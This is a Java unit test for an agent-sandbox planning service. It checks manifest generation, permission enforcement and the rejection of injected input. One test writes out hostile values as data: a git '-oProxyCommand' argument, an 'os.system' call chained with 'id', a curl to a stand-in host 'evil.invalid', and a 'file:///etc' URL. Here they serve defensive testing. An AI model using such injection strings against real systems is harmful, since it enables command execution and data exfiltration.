package com.hub.eval.service.sut;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;
import static org.mockito.Mockito.mock;

import com.hub.clients.controlplane.ControlPlaneClient;
import com.hub.core.dto.sut.AgentSandboxPlanRequest;
import com.hub.core.enums.ErrorCode;
import com.hub.core.enums.Permission;
import com.hub.core.exception.HubException;
import com.hub.eval.mapper.sut.SutRegistryMapper;
import com.hub.eval.scheduler.InferenceRateLimiter;
import com.hub.eval.sut.SutAdapters;
import com.hub.eval.sut.SutEndpointPolicy;
import com.hub.infra.security.AuthorizationProperties;
import org.junit.jupiter.api.Test;
import org.springframework.mock.web.MockHttpServletRequest;

/**
 * 验证开源 Agent 隔离沙箱清单规划、SUT 预设生成、RBAC 鉴权与命令注入防护。
 */
class AgentSandboxPlanTest {

    /** 被测登记与规划服务。 */
    private final SutRegistryService service = new SutRegistryService(
            mock(SutRegistryMapper.class),
            mock(SutAdapters.class),
            mock(InferenceRateLimiter.class),
            mock(SutEndpointPolicy.class),
            mock(ControlPlaneClient.class),
            new AuthorizationProperties());

    /** 合法输入生成固定 Commit SHA 清单、gVisor 运行时声明及 agent-trace 用量映射。 */
    @Test
    void buildsValidatedManifestAndAgentTraceRegistrationPreset() {
        var req = validRequest();
        req.setOciRuntime("runsc");
        var plan = service.planAgentSandbox("p1", req, request("p1", Permission.SUT_WRITE));

        assertThat(plan.getManifestYaml())
                .contains("name: demo-agent")
                .contains("commitSha: \"" + req.getCommitSha() + "\"")
                .contains("ociRuntime: runsc")
                .contains("maxCallsPerSample: 12");
        assertThat(plan.getLaunchCommand()).contains("-HostPort 18095").contains("-ServeMinutes 30");
        assertThat(plan.getPrivateOriginFlag()).isEqualTo("HUB_SUT_ALLOWED_PRIVATE_ORIGINS=http://127.0.0.1:18095");
        assertThat(plan.getSutRegistration().getAdapterId()).isEqualTo("agent-trace");
        assertThat(plan.getSutRegistration().getVersion()).isEqualTo(req.getCommitSha());
        assertThat(plan.getSutRegistration().getEndpoint()).hasToString("http://127.0.0.1:18095/predict");
        assertThat(plan.getSutRegistration().getConfig()).containsKey("usageMapping");
    }

    /** 缺少 SUT_WRITE 权限时必须拒绝访问。 */
    @Test
    void enforcesSutWriteAuthorization() {
        var req = validRequest();
        assertThatThrownBy(() -> service.planAgentSandbox("p1", req, request("p1", Permission.PROJECT_READ)))
                .isInstanceOfSatisfying(HubException.class, ex ->
                        assertThat(ex.getErrorCode()).isEqualTo(ErrorCode.FORBIDDEN));
    }

    /** 阻断仓库参数注入、复合 Shell 控制符、非法 Python 入口且不回显恶意原文。 */
    @Test
    void rejectsShellMetacharactersAndInvalidUrlsWithoutEchoingPayload() {
        String marker = "secret-injected-payload";

        var badRepo = validRequest();
        badRepo.setRepoUrl("-oProxyCommand=" + marker);
        assertInvalidWithoutEcho(badRepo, marker);

        var badCallable = validRequest();
        badCallable.setEntryType("python-callable");
        badCallable.setEntry("os.system:" + marker + ";id");
        assertInvalidWithoutEcho(badCallable, marker);

        var badCli = validRequest();
        badCli.setEntryType("cli");
        badCli.setEntry("python run.py && curl http://evil.invalid/" + marker);
        assertInvalidWithoutEcho(badCli, marker);

        var unclosedQuote = validRequest();
        unclosedQuote.setEntryType("cli");
        unclosedQuote.setEntry("python \"unclosed_" + marker);
        assertInvalidWithoutEcho(unclosedQuote, marker);

        var badUpstream = validRequest();
        badUpstream.setUpstreamUrl("file:///etc/" + marker);
        assertInvalidWithoutEcho(badUpstream, marker);
    }

    /**
     * 断言非法请求抛出 INVALID_ARGUMENT 且异常消息不回显输入标记。
     *
     * @param req 非法规划请求。
     * @param forbiddenMarker 禁止出现在错误消息中的敏感标记。
     */
    private void assertInvalidWithoutEcho(AgentSandboxPlanRequest req, String forbiddenMarker) {
        assertThatThrownBy(() -> service.planAgentSandbox("p1", req, request("p1", Permission.SUT_WRITE)))
                .isInstanceOfSatisfying(HubException.class, ex -> {
                    assertThat(ex.getErrorCode()).isEqualTo(ErrorCode.INVALID_ARGUMENT);
                    assertThat(ex.getMessage()).doesNotContain(forbiddenMarker);
                });
    }

    /**
     * 构造合法沙箱规划请求。
     *
     * @return 默认合法请求。
     */
    private static AgentSandboxPlanRequest validRequest() {
        var req = new AgentSandboxPlanRequest();
        req.setName("demo-agent");
        req.setRepoUrl("https://github.com/example/demo-agent.git");
        req.setCommitSha("0123456789abcdef0123456789abcdef01234567");
        req.setEntryType("python-callable");
        req.setEntry("agent.main:solve");
        req.setHostPort(18095);
        req.setUpstreamUrl("http://host.docker.internal:11434/v1");
        req.setModel("qwen2.5:14b");
        req.setMaxCallsPerSample(12);
        req.setMaxTokensPerSample(16000);
        req.setCpus(2.0);
        req.setMemoryMb(2048);
        req.setSampleTimeoutSeconds(90);
        return req;
    }

    /**
     * 创建包含项目权限上下文的模拟 HTTP 请求。
     *
     * @param project 项目标识。
     * @param permission 授予权限。
     * @return 模拟 HTTP 请求。
     */
    private static MockHttpServletRequest request(String project, Permission permission) {
        var http = new MockHttpServletRequest();
        http.setAttribute("hub.authorizedProject", project);
        http.setAttribute("hub.authorizedPermission", permission);
        http.setAttribute("hub.subject", "tester");
        return http;
    }
}
